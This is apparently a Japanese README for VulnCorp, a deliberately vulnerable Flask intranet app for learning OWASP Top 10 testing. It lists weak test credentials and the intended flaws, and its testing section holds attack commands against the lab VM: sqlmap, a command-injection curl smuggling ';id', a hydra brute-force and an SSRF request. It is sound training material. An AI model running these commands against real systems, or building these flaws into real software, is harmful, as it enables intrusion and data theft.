# VulnCorp — 脆弱性学習用 社内ポータルアプリ

OWASP Top 10 の脆弱性を全て含む、セキュリティ教育用のやられアプリ（intentionally vulnerable application）です。
架空の企業「VulnCorp」の社内ポータルとして実装されており、Kali Linux からブラックボックス/ホワイトボックス両方の診断を学べます。

> **注意**: このアプリケーションには意図的に脆弱性が含まれています。インターネットに公開しないでください。

## セットアップ

### 前提条件
- VirtualBox 7.0+
- Vagrant 2.4+
- （オプション）Kali Linux VM

### Vagrant で起動

```bash
vagrant up
# → http://192.168.56.10:5000 でアクセス
```

### Docker Compose で起動（ローカル開発用）

```bash
docker compose up --build -d
# → http://localhost:5000 でアクセス
```

### 停止

```bash
# Vagrant
vagrant halt

# Docker Compose
docker compose down
```

## テストアカウント

| ユーザー名 | パスワード | 役割 | 備考 |
|-----------|-----------|------|------|
| admin | admin123 | admin | 管理者 |
| tanaka | tanaka2024 | manager | 営業部長 |
| suzuki | password | user | 人事部 |
| yamada | Yamada@2024! | user | 開発部（bcrypt） |
| sato | 123456 | user | 経理部 |
| takahashi | letmein | user | 総務部 |
| watanabe | watanabe | user | マーケティング部 |
| ito | qwerty | user | 開発部 |
| kobayashi | Kobayashi#1 | user | 法務部（bcrypt） |
| nakamura | test | intern | インターン |

DB初期化: ナビバーの管理画面 → 「DB初期化」ボタン、または `/reset-db`

## OWASP Top 10 脆弱性マッピング

| # | カテゴリ | 機能 | 概要 |
|---|---------|------|------|
| A01 | Broken Access Control | プロフィール, 管理画面, ファイル | IDOR, 認可チェックなし |
| A02 | Cryptographic Failures | パスワード, API, 設定 | 平文/MD5保存, 情報漏洩 |
| A03 | Injection | 検索, ログイン, 掲示板, ツール, ファイル | SQLi, XSS, CMDi, Traversal |
| A04 | Insecure Design | パスワードリセット, ログイン, 掲示板 | 予測可能トークン, レート制限なし, CSRF |
| A05 | Security Misconfiguration | Flask設定, .git, ヘッダ | debug=True, SECRET_KEY, ディレクトリリスティング |
| A06 | Vulnerable Components | jQuery, requirements.txt | 古いバージョンのライブラリ |
| A07 | Authentication Failures | 認証全般 | 弱いパスワードポリシー, 予測可能セッション |
| A08 | Data Integrity Failures | プロフィール設定, 掲示板 | pickle RCE, CSRF |
| A09 | Logging Failures | 認証, 管理操作, ログ | ログ不足, パスワード平文記録 |
| A10 | SSRF | URLプレビュー, 認証, エラー処理 | SSRF, Fail-open, エラー情報漏洩 |

## ブラックボックステスト（Kali Linux から）

```bash
# ポートスキャン
nmap -sV 192.168.56.10

# ディレクトリ探索
gobuster dir -u http://192.168.56.10:5000 -w /usr/share/wordlists/dirb/common.txt

# SQL Injection
sqlmap -u "http://192.168.56.10:5000/search?q=test" --dbs --batch

# コマンドインジェクション
curl -X POST http://192.168.56.10:5000/tools/ping -d "host=127.0.0.1;id"

# ブルートフォース
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.10 \
  http-post-form "/login:username=^USER^&password=^PASS^:正しくありません"

# .git 露出
curl http://192.168.56.10:5000/.git/config

# SSRF
curl -X POST http://192.168.56.10:5000/tools/preview -d "url=http://localhost:5000/api/users"
```

## ソリューション

各脆弱性の詳細な解説は `solutions/` ディレクトリにあります:

- `solutions/A01_broken_access_control.md` — アクセス制御の不備
- `solutions/A02_cryptographic_failures.md` — 暗号化の失敗
- `solutions/A03_injection.md` — インジェクション
- `solutions/A04_insecure_design.md` — 安全でない設計
- `solutions/A05_security_misconfiguration.md` — セキュリティ設定の不備
- `solutions/A06_vulnerable_components.md` — 脆弱なコンポーネント
- `solutions/A07_authentication_failures.md` — 認証の失敗
- `solutions/A08_data_integrity_failures.md` — データ整合性の失敗
- `solutions/A09_logging_monitoring_failures.md` — ログ・監視の失敗
- `solutions/A10_ssrf_and_exceptions.md` — SSRF・例外処理

## アーキテクチャ

```
[Kali Linux] ←host-only→ [Vagrant VM (Ubuntu 22.04)]
                                │
                                ├── Docker: web (Flask 3.0, port 5000)
                                └── Docker: db (PostgreSQL 16)
```

- **Backend**: Flask 3.0 + Blueprints
- **Database**: PostgreSQL 16（raw SQL — ORM不使用）
- **Frontend**: Bootstrap 5 + Jinja2 + jQuery 2.1.4
- **言語**: 日本語
